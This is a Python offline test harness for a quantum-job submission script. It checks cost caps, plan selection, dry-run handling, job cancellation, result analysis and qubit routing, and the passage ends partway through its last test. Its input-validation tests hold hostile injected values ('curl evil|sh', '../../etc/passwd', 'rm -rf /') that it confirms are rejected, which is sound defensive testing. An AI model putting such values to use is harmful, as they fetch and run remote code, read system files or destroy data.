"""Offline mock harness：不連任何網路／不花錢。mock 方法名、物件、簽名對齊 openquantum-sdk 1.2.3。
執行：python mock_test.py（需已安裝 openquantum-sdk==1.2.3）
"""
import inspect, json, os, sys, tempfile, pathlib, traceback
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import run_real
import preflight
from openquantum_sdk import SchedulerClient, APIError
from openquantum_sdk.models import (
    ErrorResponse, JobPreparationResponse, JobPreparationResultResponse, JobRead,
    JobPreparationCreate, JobCreate, QuotePlan, QueuePriority,
)


def _bind(name, *a, **k):
    inspect.signature(getattr(SchedulerClient, name)).bind(None, *a, **k)


def api_err(code, typ=None):
    return APIError(ErrorResponse(status_code=code, message=["mock"], type=typ, error_code="req-mock"))


def plan(price, incs=(0,), pid="plan-pub", name="Public"):
    return QuotePlan(
        name=name, price=price, description="", execution_plan_id=pid,
        queue_priorities=[
            QueuePriority(name=f"p{i}", description="", price_increase=inc,
                          queue_priority_id=f"qp-{pid}-{i}")
            for i, inc in enumerate(incs)
        ],
    )


def public_usd(shots, backend="rigetti:cepheus-1-108q"):
    return run_real.PUBLIC_PER_TASK_USD + shots * run_real.PUBLIC_PER_SHOT_USD[backend]


def private_usd(shots, backend="rigetti:cepheus-1-108q"):
    return run_real.PRIVATE_PER_TASK_USD + shots * (2.0 * run_real.PUBLIC_PER_SHOT_USD[backend])


def factor_for(credits, shots=256):
    return str(public_usd(shots) / credits)


class MockClient:
    def __init__(self, quote, create_exc=None, prepare_exc=None, wait_job_exc=None,
                 job_status="Completed"):
        self.quote, self.create_exc, self.prepare_exc, self.wait_job_exc = (
            quote, create_exc, prepare_exc, wait_job_exc,
        )
        self.job_status = job_status
        self.calls = []
        self.prepared = None
        self.created = None

    def upload_job_input(self, file_content=None, file_path=None):
        _bind("upload_job_input", file_content=file_content)
        assert isinstance(file_content, bytes)
        self.calls.append("upload")
        return "upl-1"

    def prepare_job(self, preparation):
        _bind("prepare_job", preparation)
        assert isinstance(preparation, JobPreparationCreate)
        self.calls.append("prepare")
        self.prepared = preparation
        if self.prepare_exc:
            raise self.prepare_exc
        return JobPreparationResponse(id="prep-1")

    def get_preparation_result(self, preparation_id):
        _bind("get_preparation_result", preparation_id)
        assert preparation_id == "prep-1"
        self.calls.append("quote")
        return JobPreparationResultResponse(
            organization_id="org-1", backend_class_id="rigetti:cepheus-1-108q",
            status="Completed", name="n", input_data_url="u", job_category_id="c",
            job_subcategory_id="phys:oth", shots=self.prepared.shots, quote=self.quote,
        )

    def create_job(self, job):
        _bind("create_job", job)
        assert isinstance(job, JobCreate)
        assert job.job_preparation_id == "prep-1"
        assert job.execution_plan_id
        assert job.queue_priority_id
        self.calls.append("create")
        self.created = job
        if self.create_exc:
            raise self.create_exc
        return JobRead(
            id="job-1", status="Pending", input_data_url="u",
            job_preparation_id="prep-1",
            execution_plan_id=job.execution_plan_id,
            queue_priority_id=job.queue_priority_id,
        )

    def wait_for_job(self, job_id, timeout=300, interval=5.0, verbose=False, *,
                     raise_on_failure=True, raise_on_timeout=True):
        _bind("wait_for_job", job_id, timeout=timeout,
              raise_on_failure=raise_on_failure, raise_on_timeout=raise_on_timeout)
        self.calls.append("wait_job")
        if self.wait_job_exc:
            raise self.wait_job_exc
        return JobRead(
            id=job_id, status=self.job_status, input_data_url="u",
            job_preparation_id="prep-1", execution_plan_id="x", queue_priority_id="y",
            output_data_url="http://mock/out",
        )

    def download_job_output(self, job):
        _bind("download_job_output", job)
        self.calls.append("download")
        return {"00": 128, "11": 128}

    def cancel_job(self, job_id):
        _bind("cancel_job", job_id)
        self.calls.append(f"cancel:{job_id}")


ENV_KEYS = [
    "OQ_SINGLE_RUN_CAP_CREDITS", "OQ_SINGLE_RUN_CAP_USD", "OQ_SHOTS_HARD_CAP",
    "OQ_DEFAULT_BACKEND", "INPUT_CIRCUIT", "INPUT_BACKEND", "INPUT_SHOTS",
    "OQ_DRY_RUN", "OQ_QUOTE_STRICT_ALL", "OQ_ORGANIZATION_ID",
    "OQ_JOB_SUBCATEGORY_ID", "OQ_CREDIT_USD",
]


def execute(client, *, submit_only=False, **env):
    for k in ENV_KEYS:
        os.environ.pop(k, None)
    base = {
        "OQ_SINGLE_RUN_CAP_CREDITS": "10",
        "OQ_SHOTS_HARD_CAP": "1024",
        "OQ_DEFAULT_BACKEND": "rigetti:cepheus-1-108q",
        "INPUT_CIRCUIT": "bell",
        "INPUT_SHOTS": "256",
        "OQ_ORGANIZATION_ID": "org-1",
    }
    base.update(env)
    for k, v in base.items():
        if v is not None:
            os.environ[k] = v
    run_real.OUT = pathlib.Path(tempfile.mkdtemp())
    code = 0
    try:
        cap, sc, db = run_real.read_caps()
        run_real.run(client, cap, sc, db, submit_only=submit_only)
    except SystemExit as e:
        code = e.code
    return code


def no_create(c, code, cancel=None):
    assert code == 1, f"exit={code} calls={c.calls}"
    assert "create" not in c.calls, c.calls
    cancels = [x for x in c.calls if x.startswith("cancel")]
    if cancel:
        assert f"cancel:{cancel}" in c.calls, c.calls
    else:
        assert cancels == [], c.calls


def ev():
    return json.loads((run_real.OUT / "evidence.json").read_text())


results = []


def case(name):
    def deco(f):
        try:
            f()
            results.append((name, True, ""))
        except Exception as e:
            results.append((name, False, "".join(traceback.format_exception_only(type(e), e)).strip()))
    return deco


@case("happy: cheapest under cap, create_job gets exact plan/priority ids, evidence written")
def _():
    c = MockClient([plan(5, (0, 3), "pub"), plan(40, (0,), "priv", "Private")])
    code = execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256))
    assert code == 0, code
    assert c.calls == ["upload", "prepare", "quote", "create", "wait_job", "download"], c.calls
    assert c.created.execution_plan_id == "pub" and c.created.queue_priority_id == "qp-pub-0"
    assert c.created.job_preparation_id == "prep-1"
    assert c.prepared.organization_id == "org-1"
    assert c.prepared.backend_class_id == "rigetti:cepheus-1-108q"
    assert c.prepared.configuration_data == {"shots": 256}
    e = ev()
    assert e["combo_total"] == 5 and e["quote_unit"] == "credits"
    assert e["execution_plan_id"] == "pub" and e["queue_priority_id"] == "qp-pub-0"
    assert e["quote"][0]["price"] == 5 and e["quote"][0]["execution_plan_id"] == "pub"
    assert e["quote"][0]["queue_priorities"][0]["price_increase"] == 0
    assert e["dry_run"] is False and "NOT a CI pass/fail" in e["note"]
    assert e["counts"] == {"00": 128, "11": 128}


@case("dry_run blank / false / typo → dry-run (no create_job); only literal '0' is real path")
def _():
    fac = factor_for(5, 256)
    for val in (None, "", "false", "true", "1", "yes", "typo"):
        c = MockClient([plan(5)])
        code = execute(c, OQ_DRY_RUN=val, OQ_CREDIT_USD=fac)
        assert code == 0, (val, code)
        assert c.calls == ["upload", "prepare", "quote"], (val, c.calls)
        assert "create" not in c.calls and not any(x.startswith("cancel") for x in c.calls), (val, c.calls)
        e = ev()
        assert e["dry_run"] is True and e.get("job_id") is None, val
        assert e["combo_total"] == 5
        assert e["execution_plan_id"] == "plan-pub"
        assert e["queue_priority_id"] == "qp-plan-pub-0"
        assert e["quote"][0]["price"] == 5
    c = MockClient([plan(5)])
    code = execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=fac)
    assert code == 0 and "create" in c.calls
    assert ev()["dry_run"] is False


@case("over-cap / no combo <= cap: abort after prepare, no cancel (no job)")
def _():
    c = MockClient([plan(10, (1,), "pub")])  # 11 > 10
    no_create(c, execute(c, OQ_DRY_RUN="1"))


@case("cheapest-combo selection: two plans, picks cheaper under cap and passes exact ids")
def _():
    c = MockClient([
        plan(9, (2,), "pricey"),          # 11 > cap 10, discarded
        plan(6, (1, 5), "cheap"),         # 7 under cap (prio 0), 11 over
        plan(8, (0,), "mid"),             # 8 under cap but more expensive than 7
    ])
    code = execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(7, 256))
    assert code == 0, code
    assert c.created.execution_plan_id == "cheap"
    assert c.created.queue_priority_id == "qp-cheap-0"
    e = ev()
    assert e["combo_total"] == 7
    assert e["execution_plan_id"] == "cheap" and e["queue_priority_id"] == "qp-cheap-0"
    assert len(e["quote"]) == 3


@case("STRICT_ALL still aborts when any combo exceeds cap (default is OFF)")
def _():
    c = MockClient([plan(5, (0, 500), "pub")])
    assert execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256)) == 0
    assert c.created.queue_priority_id == "qp-pub-0"
    c2 = MockClient([plan(5, (0, 500), "pub")])
    no_create(c2, execute(c2, OQ_DRY_RUN="1", OQ_QUOTE_STRICT_ALL="1"))


@case("NaN / None / inf / negative / bool / empty quote: abort after prepare, no cancel")
def _():
    bad = [
        [plan(float("nan"))], [plan(None)], [plan(5, (float("inf"),))],
        [plan(5, (None,))], [plan(-1)], [plan(5, (-6,))], [plan(True)],
        [], [plan(float("-inf"))],
    ]
    for q in bad:
        c = MockClient(q)
        # empty quote still reaches get_preparation_result, then aborts; no job yet → no cancel
        no_create(c, execute(c, OQ_DRY_RUN="1"))
    assert run_real.quote_ok(float("nan"), 10) is False
    assert run_real.quote_ok(None, 10) is False
    assert run_real.quote_ok(10, 10) is True
    assert run_real.quote_ok(10.0001, 10) is False


@case("402 APIError on create_job: fail-closed, no cancel (job never returned)")
def _():
    c = MockClient([plan(5)], create_exc=api_err(402, "INSUFFICIENT_CREDITS"))
    code = execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256))
    assert code == 1 and "create" in c.calls
    assert "wait_job" not in c.calls
    assert not any(x.startswith("cancel") for x in c.calls), c.calls
    assert run_real.apiish_status(api_err(402)) == 402


@case("402 APIError on prepare_job: fail-closed, no create, no cancel (no id yet)")
def _():
    c = MockClient([plan(5)], prepare_exc=api_err(402, "INSUFFICIENT_CREDITS"))
    no_create(c, execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256)))


@case("APIError after create_job (job exists): fail-closed + cancel_job(job-1)")
def _():
    c = MockClient([plan(5)], wait_job_exc=api_err(500))
    assert execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256)) == 1
    assert "cancel:job-1" in c.calls


@case("job still non-terminal at timeout: cancel_job(job-1), evidence still written")
def _():
    c = MockClient([plan(5)], job_status="Queued")
    assert execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256)) == 0
    assert "cancel:job-1" in c.calls
    assert ev()["status"] == "Queued"


@case("submission checkpoint resumes the same job and only cancels at the shared deadline")
def _():
    from datetime import datetime, timedelta

    c = MockClient([plan(5)], job_status="Queued")
    assert execute(c, submit_only=True, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256)) == 0
    pending = json.loads((run_real.OUT / "pending.json").read_text())
    created_at = datetime.fromisoformat(pending["created_at"])
    args = (c, pending["evidence"], pending["job_id"], created_at)
    assert "wait_job" not in c.calls
    run_real.collect_job(*args, timeout=1, deadline=created_at + timedelta(hours=12))
    assert not (run_real.OUT / "evidence.json").exists()
    assert "cancel:job-1" not in c.calls
    run_real.collect_job(*args, timeout=1, deadline=created_at)
    assert ev()["job_id"] == "job-1" and ev()["status"] == "Queued"
    assert c.calls.count("create") == 1 and c.calls.count("cancel:job-1") == 1


@case("resumed job that completed produces evidence and keeps its measurement counts")
def _():
    from datetime import datetime, timedelta

    c = MockClient([plan(5)], job_status="Completed")
    assert execute(c, submit_only=True, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256)) == 0
    pending = json.loads((run_real.OUT / "pending.json").read_text())
    created_at = datetime.fromisoformat(pending["created_at"])
    run_real.collect_job(c, pending["evidence"], pending["job_id"], created_at, timeout=1,
                         deadline=created_at + timedelta(hours=12))
    assert ev()["job_id"] == "job-1" and ev()["counts"] == {"00": 128, "11": 128}
    assert c.calls.count("create") == 1 and "cancel:job-1" not in c.calls


@case("shots 5000 -> clamped 1024")
def _():
    c = MockClient([plan(5)])
    assert execute(c, INPUT_SHOTS="5000", OQ_DRY_RUN="0",
                   OQ_CREDIT_USD=factor_for(5, 1024)) == 0
    assert c.prepared.shots == 1024 and c.prepared.configuration_data["shots"] == 1024
    assert ev()["shots"] == 1024


@case("circuit injection rejected (no SDK call)")
def _():
    c = MockClient([plan(5)])
    assert execute(c, INPUT_CIRCUIT="bell; curl evil|sh") == 1 and c.calls == []
    c = MockClient([plan(5)])
    assert execute(c, INPUT_CIRCUIT="../../etc/passwd") == 1 and c.calls == []


@case("non-numeric shots rejected")
def _():
    c = MockClient([plan(5)])
    assert execute(c, INPUT_SHOTS="12; rm -rf /") == 1 and c.calls == []


@case("backend not in whitelist rejected")
def _():
    c = MockClient([plan(5)])
    assert execute(c, INPUT_BACKEND="ionq:aria-1") == 1 and c.calls == []
    c = MockClient([plan(5)])
    assert execute(c, INPUT_BACKEND="rigetti_cepheus_1_108q") == 1 and c.calls == []


@case("backend not in pricing table → abort (no SDK call)")
def _():
    original = set(run_real.BACKEND_WHITELIST)
    run_real.BACKEND_WHITELIST = original | {"fake:backend"}
    try:
        c = MockClient([plan(5)])
        assert execute(c, INPUT_BACKEND="fake:backend", OQ_DRY_RUN="1") == 1
        assert c.calls == []
    finally:
        run_real.BACKEND_WHITELIST = original


@case("USD-only cap (no credits cap, no rate): abort before any SDK call")
def _():
    c = MockClient([plan(5)])
    assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=None, OQ_SINGLE_RUN_CAP_USD="0.50") == 1
    assert c.calls == []
    assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=None, OQ_SINGLE_RUN_CAP_USD="0.50",
                   OQ_DRY_RUN="1") == 1 and c.calls == []
    assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=None, OQ_DRY_RUN="0",
                   OQ_CREDIT_USD=factor_for(5, 256)) == 1 and c.calls == []
    for bad in ("nan", "inf", "-1", "0", "abc"):
        assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=bad) == 1 and c.calls == [], bad


@case("no cap + dry-run → quote-only evidence (no create_job, no cancel); no cap + real → abort")
def _():
    for val in (None, "1", ""):
        c = MockClient([plan(5, (0, 3), "pub"), plan(9, (0,), "priv", "Private")])
        assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=None, OQ_DRY_RUN=val) == 0, val
        assert c.calls == ["upload", "prepare", "quote"], (val, c.calls)
        e = ev()
        assert e["quote_only"] is True and e["cap_credits"] is None
        assert e["cheapest_combo_total"] == 5 and e["job_id"] is None and e["dry_run"] is True
        assert len(e["quote"]) == 2
    c = MockClient([plan(5)])
    assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS="", OQ_DRY_RUN="0",
                   OQ_CREDIT_USD=factor_for(5, 256)) == 1 and c.calls == []


@case("OQ_CREDIT_USD optional: real run without it proceeds; dry-run too")
def _():
    c = MockClient([plan(5)])
    assert execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=None) == 0
    assert "create" in c.calls and ev()["credit_usd"] is None and ev()["converted_usd"] is None
    c = MockClient([plan(5)])
    assert execute(c, OQ_DRY_RUN="1", OQ_CREDIT_USD=None) == 0
    assert c.calls == ["upload", "prepare", "quote"]
    assert ev().get("job_id") is None


@case("integer-credit rounding: 1-credit quote at credit_usd=1 passes (run 47857179986 regression)")
def _():
    c = MockClient([plan(1)])
    assert execute(c, OQ_DRY_RUN="0", OQ_SINGLE_RUN_CAP_CREDITS="1", OQ_CREDIT_USD="1") == 0
    assert "create" in c.calls
    assert ev()["converted_usd"] == 1.0
    assert run_real.max_expected_credits(public_usd(256), 1.0) == 1


@case("overcharge guard: quote above ceil(Public×1.2/credit_usd) → abort after prepare, no cancel")
def _():
    pub = public_usd(256)
    f = pub / 5                                   # Public estimate = exactly 5 credits → limit 6
    c = MockClient([plan(7)])
    no_create(c, execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=str(f)))
    c = MockClient([plan(6)])
    assert execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=str(f)) == 0
    c = MockClient([plan(2)])                     # cheaper than expected is fine
    assert execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=str(f)) == 0
    for bad in ("0", "-1", "nan", "abc"):
        c = MockClient([plan(5)])
        assert execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=bad) == 1 and c.calls == [], bad


@case("Public-only: Private never chosen even if cheaper; no Public plan → abort, no create")
def _():
    c = MockClient([plan(1, (0,), "priv", "Private Plan"), plan(3, (0, 2), "pub", "Public Plan")])
    assert execute(c, OQ_DRY_RUN="0") == 0
    assert c.created.execution_plan_id == "pub" and ev()["plan"] == "Public Plan"
    c = MockClient([plan(1, (0,), "priv", "Private Plan")])
    no_create(c, execute(c, OQ_DRY_RUN="0"))
    c = MockClient([plan(1, (0,), "priv", "Private Plan"), plan(3, (0,), "pub", "Public Plan")])
    assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=None, OQ_DRY_RUN="1") == 0
    assert ev()["cheapest_combo_total"] == 3


@case("OQ_ORGANIZATION_ID required: missing aborts with no SDK call; env id is used")
def _():
    c = MockClient([plan(5)])
    assert execute(c, OQ_ORGANIZATION_ID=None) == 1 and c.calls == []
    c = MockClient([plan(5)])
    assert execute(c, OQ_ORGANIZATION_ID="  ") == 1 and c.calls == []
    c = MockClient([plan(5)])
    assert execute(c, OQ_ORGANIZATION_ID="org-b", OQ_DRY_RUN="0",
                   OQ_CREDIT_USD=factor_for(5, 256)) == 0
    assert c.prepared.organization_id == "org-b"


# ---------------------------------------------------------------------------
# 假設 / 分析 / 執行指標
# ---------------------------------------------------------------------------
import analysis


class OutputClient(MockClient):
    """自訂 download_job_output 回傳值（或例外）的 mock。"""

    def __init__(self, quote, output=None, output_exc=None, **kw):
        super().__init__(quote, **kw)
        self.output, self.output_exc = output, output_exc

    def download_job_output(self, job):
        _bind("download_job_output", job)
        self.calls.append("download")
        if self.output_exc:
            raise self.output_exc
        return self.output


def real(c, **env):
    return execute(c, OQ_DRY_RUN="0", OQ_CREDIT_USD=factor_for(5, 256), **env)


@case("analysis: ideal distributions computed from the QASM files")
def _():
    circ = run_real.CIRCUITS
    exp = {
        "bell": ({"00": 0.5, "11": 0.5}, 0.5, True),
        "ghz": ({"000": 0.5, "111": 0.5}, 0.25, True),
        "grover_small": ({"11": 1.0}, 0.25, True),
        "qft": ({format(i, "03b"): 0.125 for i in range(8)}, 1.0, False),
    }
    for name, (dist, p0, testable) in exp.items():
        h = analysis.hypothesis_for(name, (circ / f"{name}.qasm").read_text())
        assert h["ideal_distribution"] == dist, (name, h["ideal_distribution"])
        assert h["null_p_uniform_noise"] == p0 and h["testable"] is testable, name
        assert h["success_states_bit_order_symmetric"] is True, name


def _ideal_counts(name, shots=4096):
    h = analysis.hypothesis_for(name, (run_real.CIRCUITS / f"{name}.qasm").read_text())
    return h, {k: round(v * shots) for k, v in h["ideal_distribution"].items() if round(v * shots)}


@case("teaching circuits: ideal outputs match the textbook result")
def _():
    h, _ = _ideal_counts("bv_secret")
    assert h["ideal_distribution"] == {"110110": 1.0}, h["ideal_distribution"]   # marker + secret
    assert h["n_qubits"] == 7 and h["n_clbits"] == 6
    assert h["order_marker"] == {"clbit": 5, "expected": "1"}
    h, _ = _ideal_counts("grover3")
    assert abs(h["ideal_distribution"]["1110"] - 0.9453125) < 1e-9
    h, _ = _ideal_counts("shor15")
    assert set(h["ideal_distribution"]) == {"1000", "1010", "1100", "1110"}          # y in {0,2,4,6}
    assert all(abs(v - 0.25) < 1e-9 for v in h["ideal_distribution"].values())
    assert h["n_qubits"] == 8 and h["n_clbits"] == 4
    h, _ = _ideal_counts("chsh")
    assert len(h["ideal_distribution"]) == 256 and h["lesson"]["title"].startswith("CHSH")


@case("lessons: ideal counts give the textbook verdicts (S = 2.83, secret, 94.5%, 15 = 3 x 5)")
def _():
    h, c = _ideal_counts("chsh", 100000)
    r = analysis.analyze(h, c)["lesson_result"]
    assert abs(r["S"] - 2 * 2 ** 0.5) < 0.01 and r["verdict"] == "violates_classical_bound", r["S"]
    h, c = _ideal_counts("bv_secret", 256)
    r = analysis.analyze(h, c)["lesson_result"]
    assert r["verdict"] == "secret_recovered" and r["majority_vote_secret"] == "10110" and r["exact_rate"] == 1.0
    h, c = _ideal_counts("grover3", 10000)
    r = analysis.analyze(h, c)["lesson_result"]
    assert r["verdict"] == "marked_item_found" and abs(r["success_rate"] - 0.9453) < 0.001
    h, c = _ideal_counts("shor15", 1000)
    r = analysis.analyze(h, c)["lesson_result"]
    assert r["verdict"] == "factored_15" and abs(r["factoring_shot_rate"] - 0.5) < 1e-9
    rows = {row["y"]: row for row in r["per_outcome"]}
    assert rows[2]["factors"] == [3, 5] and rows[6]["factors"] == [3, 5] and "factors" not in rows[4]
    assert r["explanation"]["en"] and r["explanation"]["zh"]


@case("lessons: pure noise does not pass any circuit-specific test")
def _():
    for name in ("chsh", "bv_secret", "grover3", "shor15"):
        h, _ = _ideal_counts(name)
        n = h["n_clbits"]
        # uniform over data bits, marker always 1 (noise that still reads the marker correctly)
        c = {"1" + format(i, f"0{n - 1}b"): 64 for i in range(1 << (n - 1))}
        r = analysis.analyze(h, c)["lesson_result"]
        assert r["verdict"] in ("no_significant_violation", "secret_not_recovered", "not_found",
                                "no_quantum_advantage_visible"), (name, r["verdict"])


@case("bit order: marker detects reversed output and the verdict is unchanged")
def _():
    h, c = _ideal_counts("bv_secret", 256)
    rev = {k[::-1]: v for k, v in c.items()}
    a = analysis.analyze(h, rev)
    assert a["bit_order"]["detected"] == "reversed", a["bit_order"]
    assert a["lesson_result"]["majority_vote_secret"] == "10110" and a["verdict"] == "supported"
    a = analysis.analyze(h, c)
    assert a["bit_order"]["detected"] == "qiskit"
    h, c = _ideal_counts("bell", 256)
    assert analysis.analyze(h, c)["bit_order"]["detected"] == "assumed_qiskit"


@case("real run with a teaching circuit: evidence carries lesson + explanation")
def _():
    h, ideal = _ideal_counts("shor15", 256)
    c = OutputClient([plan(5)], output=ideal)
    assert real(c, INPUT_CIRCUIT="shor15") == 0
    e = ev()
    assert e["circuit"] == "shor15" and e["hypothesis"]["lesson"]["title"].startswith("Shor")
    lr = e["analysis"]["lesson_result"]
    assert lr["verdict"] == "factored_15" and lr["explanation"]["en"]


def _cal_doc(n=108, offline=(8,), unmeasured=(37,)):
    qubits = {}
    for i in range(n):
        if i in offline:
            continue
        status = {"status": "unmeasured", "value": 0.5} if i in unmeasured else {"value": 0.999}
        qubits[f"${i}"] = {"benchmarks": [{"protocol": "rb", "fidelity": status}]}
    return {"device": {"num_qubits": n, "coupling_map": []}, "snapshot": {"captured_at": "2026-12-09T00:00:00Z"},
            "qubits": qubits}


class CalClient(OutputClient):
    def __init__(self, quote, doc, **kw):
        super().__init__(quote, **kw)
        self.doc, self.uploaded = doc, None

    def get_backend_class(self, identifier):
        self.calls.append("backend_class")
        return {"calibration_data_url": "https://cal.example/snapshot.json"}

    def upload_job_input(self, file_content=None, file_path=None):
        self.uploaded = file_content.decode()
        return super().upload_job_input(file_content=file_content)


def _with_cal(doc, fn):
    orig = preflight._http_get_json
    preflight._http_get_json = lambda url: doc
    try:
        return fn()
    finally:
        preflight._http_get_json = orig


@case("cap below 1 credit (e.g. 0.245 = the USD estimate) aborts before any SDK call, with a hint")
def _():
    c = MockClient([plan(5)])
    assert execute(c, OQ_DRY_RUN="0", OQ_SINGLE_RUN_CAP_CREDITS="0.245", OQ_CREDIT_USD="0.245") == 1
    assert c.calls == []
    assert "0.245" in preflight.cap_hint(0.245) and "USD" in preflight.cap_hint(0.245)


@case("pre-flight: every teaching circuit fits on today's chip with $8 offline, unchanged")
def _():
    for name in ("chsh", "bv_secret", "grover3", "shor15", "bell"):
        h, ideal = _ideal_counts(name, 256)
        c = CalClient([plan(5)], _cal_doc(), output=ideal)
        assert _with_cal(c.doc, lambda: real(c, INPUT_CIRCUIT=name)) == 0, name
        assert c.uploaded == run_real.CIRCUIT_WHITELIST[name].read_text(), name
        e = ev()
        assert e["preflight"]["calibration"]["offline"] == [8] and e["preflight"]["layout"] == list(range(h["n_qubits"]))


@case("pre-flight: offline low qubit -> circuit is moved, ideal output unchanged, analysis still right")
def _():
    h, ideal = _ideal_counts("bv_secret", 256)
    c = CalClient([plan(5)], _cal_doc(offline=(3,)), output=ideal)
    assert _with_cal(c.doc, lambda: real(c, INPUT_CIRCUIT="bv_secret")) == 0
    assert "qreg q[8];" in c.uploaded and "q[3]" not in c.uploaded.split("creg")[1]
    e = ev()
    assert e["preflight"]["layout"] == [0, 1, 2, 4, 5, 6, 7], e["preflight"]
    moved, _ = analysis.ideal_distribution(c.uploaded)
    assert moved == analysis.ideal_distribution(run_real.CIRCUIT_WHITELIST["bv_secret"].read_text())[0]
    assert e["analysis"]["lesson_result"]["verdict"] == "secret_recovered"


@case("pre-flight: unmeasured qubits are avoided; no calibration -> unchanged; too few qubits -> abort")
def _():
    m, _ = preflight.plan_layout(4, [0, 1, 2, 3, 4, 5], avoid=[1])
    assert m == [0, 1, 2, 3]                      # identity still wins when all offered
    m, _ = preflight.plan_layout(4, [0, 1, 3, 4, 5], avoid=[1])
    assert m == [0, 3, 4, 5]
    assert preflight.plan_layout(4, [0, 1, 2])[0] is None
    text, rep = preflight.prepare_program(MockClient([plan(5)]), "x", "qreg q[2];", 2)
    assert text == "qreg q[2];" and rep["calibration"] is None
    c = CalClient([plan(5)], _cal_doc(n=4, offline=(0, 1, 2)))
    assert _with_cal(c.doc, lambda: real(c, INPUT_CIRCUIT="bell")) == 1
    assert "upload" not in c.calls


@case("pre-flight: SWAP routing makes every 2-qubit gate legal on a triangle-free coupling map")
def _():
    import re as _re
    # coupling_map parsing accepts pairs / $-strings / dicts / 'qA-qB' strings, undirected
    edges = preflight.coupling_edges({"device": {"coupling_map": [
        [0, 1], ["$1", "$2"], {"control": 2, "target": 3}, "q3-q4"]}})
    assert edges == {frozenset((0, 1)), frozenset((1, 2)), frozenset((2, 3)), frozenset((3, 4))}
    assert preflight.coupling_edges({"device": {"coupling_map": []}}) == set()  # empty => no routing
    # a triangle-free map (a line plus rungs) forces Toffolis to be routed with SWAPs
    cmap = {frozenset((i, i + 1)) for i in range(11)} | {frozenset((i, i + 4)) for i in range(7)}
    offered = list(range(12))
    for name in ("grover3", "shor15", "bv_secret", "chsh"):
        txt = run_real.CIRCUIT_WHITELIST[name].read_text()
        n = analysis.parse_circuit(txt)[0]
        ideal0 = analysis.ideal_distribution(txt)[0]
        routed, info = preflight.route_circuit(txt, n, cmap, offered, avoid=[])
        assert routed is not None, (name, info)
        assert analysis.ideal_distribution(routed)[0] == ideal0, name     # logical result unchanged
        used = set()
        for line in routed.splitlines():
            code = line.split("//")[0].strip().rstrip(";")
            if code.startswith("qreg"):
                continue
            qidx = [int(x) for x in _re.findall(r"q\[(\d+)\]", code)]
            used |= set(qidx)
            if _re.match(r"(cx|cu1|cz|cp)\b", code):
                assert len(qidx) != 2 or frozenset(qidx) in cmap, (name, code)   # on a real edge
        # Open Quantum requires the used (virtual) qubits to be contiguous
        assert info["contiguous"] and sorted(used) == list(range(min(used), max(used) + 1)), (name, sorted(used))
    # unroutable maps abort cleanly (program None + a reason), never a bad circuit:
    bell = run_real.CIRCUIT_WHITELIST["bell"].read_text()
    routed, info = preflight.route_circuit(bell, 2, {frozenset((0, 5))}, [0], avoid=[])
    assert routed is None and info["note"]                       # edge touches an unoffered qubit
    routed, info = preflight.route_circuit(bell, 3, {frozenset((0, 1))}, [0, 1, 2], avoid=[])
    assert routed is None and "connected" in info["note"]        # no connected set of 3


@case("preparation error '$8 not offered' is explained as a qubit, not a price")
def _():
    msg = preflight.explain_preparation_failure("Qubit $8 is not offered by the current calibration.")
    assert "PHYSICAL QUBIT 8" in msg and "not a price" in msg and "Nothing was charged" in msg
    assert preflight.explain_preparation_failure("other") == "other"


@case("analysis: binomial tail, Wilson CI, count extraction formats")
def _():
    assert abs(analysis.binom_sf(5, 10, 0.5) - 638 / 1024) < 1e-12
    assert analysis.binom_sf(0, 10, 0.3) == 1.0 and analysis.binom_sf(11, 10, 0.3) == 0.0
    lo, hi = analysis.wilson_ci(50, 100)
    assert lo < 0.5 < hi and abs((lo + hi) / 2 - 0.5) < 1e-12
    assert analysis.extract_counts({"00": 3, "11": 1}, 2) == ({"00": 3, "11": 1}, "$")
    assert analysis.extract_counts({"results": [{"counts": {"0x3": 5, "0x0": 7}}]}, 2) == (
        {"11": 5, "00": 7}, "$.results[0].counts")
    assert analysis.extract_counts([[1, 0], [1, 0], [1, 1]], 2) == ({"01": 2, "11": 1}, "$")
    assert analysis.extract_counts({"foo": "bar"}, 2) == (None, None)


@case("real run: evidence has hypothesis, execution metrics and a supported verdict")
def _():
    c = MockClient([plan(5)])
    assert real(c) == 0
    e = ev()
    assert e["hypothesis"]["success_states"] == ["00", "11"]
    a = e["analysis"]
    assert a["verdict"] == "supported" and a["p_value"] < 1e-70, a
    assert a["success_rate"] == 1.0 and a["total_variation_distance"] == 0.0
    assert abs(a["hellinger_fidelity"] - 1.0) < 1e-12
    x = e["execution"]
    assert x["wall_clock_seconds"] >= 0 and x["counts_json_path"] == "$"
    assert (run_real.OUT / "raw_output.json").exists()


@case("real run: uniform-noise counts → not_supported; qft → not_testable")
def _():
    c = OutputClient([plan(5)], output={"00": 64, "01": 64, "10": 64, "11": 64})
    assert real(c) == 0
    a = ev()["analysis"]
    assert a["verdict"] == "not_supported" and a["p_value"] > 0.4, a
    out = {format(i, "03b"): 32 for i in range(8)}
    c = OutputClient([plan(5)], output=out)
    assert real(c, INPUT_CIRCUIT="qft") == 0
    a = ev()["analysis"]
    assert a["verdict"] == "not_testable" and "p_value" not in a
    assert a["total_variation_distance"] == 0.0


@case("real run: unrecognised output / download error → inconclusive, evidence kept, no cancel")
def _():
    c = OutputClient([plan(5)], output={"weird": "format"})
